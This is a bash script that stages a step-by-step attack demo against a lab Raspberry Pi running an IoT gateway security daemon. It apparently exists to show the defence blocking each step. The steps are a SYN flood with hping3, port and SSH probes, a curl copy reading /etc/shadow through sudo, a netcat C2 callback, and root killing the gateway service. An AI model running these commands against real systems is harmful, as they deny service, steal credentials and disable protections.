#!/usr/bin/env bash
# The live attack scenario, step by step. Runs on the attacker laptop.
# Attacks go over the cable (Pi 192.168.100.3); the "compromised device" steps
# run on the Pi over Wi-Fi SSH, so they still work while the laptop is blocked.
# Press Enter to start each step.
#
#   PI_SSH=user@<Pi management IP> ./scenario.sh
#   AUTO=1 ./scenario.sh                     no pauses
#   ONLY="flood host" ./scenario.sh          some steps only
#   BRUTE=1 ./scenario.sh                    add the password brute-force step
#
# Steps: flood, host, scan, [brute], c2, root.
# The c2 step blocks this laptop until the Pi reboots, so it comes last but one.
set -uo pipefail
PI=${PI:-192.168.100.3}           # Pi on the cable
ME=${ME:-192.168.100.1}           # this laptop on the cable (the "C2 server")
PI_SSH=${PI_SSH:?set PI_SSH=user@<Pi management IP>}
STEPS=${ONLY:-"flood host scan ${BRUTE:+brute} c2 root"}

B=$'\033[1m'; R=$'\033[31m'; G=$'\033[32m'; Y=$'\033[33m'; C=$'\033[36m'; D=$'\033[2m'; N=$'\033[0m'
pi() { ssh -o BatchMode=yes -o ConnectTimeout=5 "$PI_SSH" "$@"; }
title() { printf '\n%s━━ %s ━━%s\n' "$B$C" "$1" "$N"; printf '%s%s%s\n' "$D" "$2" "$N"; }
pause() { [ -n "${AUTO:-}" ] && return; printf '%s▶ Enter: %s%s' "$Y" "$1" "$N"; read -r _; }
show() { printf '%s$ %s%s\n' "$G" "$1" "$N"; }
countdown() {  # countdown <seconds> <text>
    local i
    for ((i = $1; i > 0; i--)); do printf '\r%s%s: %2d s %s' "$D" "$2" "$i" "$N"; sleep 1; done
    printf '\r%*s\r' 60 ''
}
BLOCKED_AT=0  # when the laptop was last blocked for 30 s
wait_unblock() {
    local left=$((BLOCKED_AT + 32 - $(date +%s)))
    [ "$left" -gt 0 ] && countdown "$left" "laptop still blocked, waiting"
}

step_flood() {
    title "1. SYN flood" "The laptop floods the Pi for 10 seconds. Watch the red bar and the Pi's CPU."
    pause "start the flood"
    show "sudo hping3 -S -p 80 --flood $PI    (10 s)"
    echo "flooding for 10 s ..."
    timeout -s INT 10 sudo hping3 -S -p 80 --flood "$PI" >/dev/null 2>&1
    BLOCKED_AT=$(date +%s)
    echo "Flood over. The laptop is blocked for 30 s."
}

step_host() {
    title "2. The attacker is inside the Pi" "These commands run on the Pi, as if the attacker already had a shell."
    pause "drop a payload in /tmp and run it"
    show "cp /usr/bin/curl /tmp/bot && /tmp/bot --version"
    pi 'cp /usr/bin/curl /tmp/bot && /tmp/bot --version' 2>&1 | sed "s/^/  /"
    pause "run a copy from the home directory"
    show "cp /usr/bin/curl ~/bot && ~/bot --version"
    pi 'cp /usr/bin/curl ~/bot && ~/bot --version | head -1' 2>&1 | sed "s/^/  /"
    pause "read the password file as root"
    show "sudo ~/bot file:///etc/shadow"
    pi 'sudo ~/bot -sS file:///etc/shadow' 2>&1 | sed "s/^/  /"
}

step_scan() {
    title "3. Port scan" "The laptop scans the Pi's ports."
    wait_unblock
    pause "scan"
    if command -v nmap >/dev/null; then
        show "nmap -Pn -p 1-200 $PI"
        nmap -Pn -p 1-200 "$PI" 2>&1 | grep -E 'filtered|open|done' | sed "s/^/  /"
    else
        show "probe ports 1-40 on $PI"
        for p in $(seq 1 40); do timeout 0.3 bash -c ">/dev/tcp/$PI/$p" 2>/dev/null; done
        echo "  done"
    fi
    BLOCKED_AT=$(date +%s)
}

step_brute() {
    title "3b. Password guessing" "15 quick connections to SSH, like a brute-force tool."
    wait_unblock
    pause "guess passwords"
    show "15 connections to $PI:22"
    for i in $(seq 1 15); do
        if timeout 1 bash -c ">/dev/tcp/$PI/22" 2>/dev/null; then r="${G}open${N}"; else r="${R}dropped${N}"; fi
        printf '  attempt %2d: %s\n' "$i" "$r"
    done
    BLOCKED_AT=$(date +%s)
}

step_c2() {
    title "4. Call home (C2)" "The laptop listens like a C2 server; the bot on the Pi tries to connect."
    pause "start the C2 server and let the bot call it"
    show "nc -l 4444    (on the laptop)"
    local got; got=$(mktemp)
    timeout 8 nc -l 4444 >"$got" 2>/dev/null &
    local nc_pid=$!
    sleep 1
    show "~/bot http://$ME:4444    (on the Pi)"
    pi "~/bot -sS -m 5 http://$ME:4444" 2>&1 | sed "s/^/  /"
    sleep 1; kill "$nc_pid" 2>/dev/null; wait "$nc_pid" 2>/dev/null
    if [ -s "$got" ]; then echo "  C2 received: $(head -c 80 "$got")"; else echo "  C2 server received nothing."; fi
    rm -f "$got"
    pause "can the laptop still reach the Pi?"
    show "ping -c 3 $PI"
    ping -c 3 -W 1 "$PI" 2>&1 | tail -2 | sed "s/^/  /"
}

step_root() {
    title "5. Root tries to switch the gateway off" "Commands on the Pi, as root."
    pause "kill the gateway"
    show "sudo kill -9 \$(pidof iotgwd)"
    pi 'sudo kill -9 $(pidof iotgwd)' 2>&1 | sed "s/^/  /"
    pause "stop the service"
    show "sudo systemctl stop iotgwd"
    pi 'sudo systemctl stop iotgwd' 2>&1 | sed "s/^/  /"
    show "systemctl is-active iotgwd"
    pi 'systemctl is-active iotgwd' 2>&1 | sed "s/^/  $G/;s/\$/$N/"
}

printf '%sAttack scenario against the iotgwd gateway%s\n' "$B" "$N"
printf '%sPi on the cable: %s   control: %s%s\n' "$D" "$PI" "$PI_SSH" "$N"
if ! pi true 2>/dev/null; then echo "${R}cannot SSH to $PI_SSH${N}"; exit 1; fi
pi 'rm -f /tmp/bot ~/bot' 2>/dev/null
[ -n "${AUTO:-}" ] || sudo -v   # ask for the laptop's sudo password now, not mid-demo
printf '%sReady. Point at the dashboard on the left.%s\n' "$G" "$N"
for s in $STEPS; do "step_$s"; done
pi 'rm -f /tmp/bot ~/bot' 2>/dev/null
printf '\n%sScenario finished.%s %sThe laptop stays blocked until the Pi reboots: ssh %s sudo reboot%s\n' \
    "$B$G" "$N" "$D" "$PI_SSH" "$N"
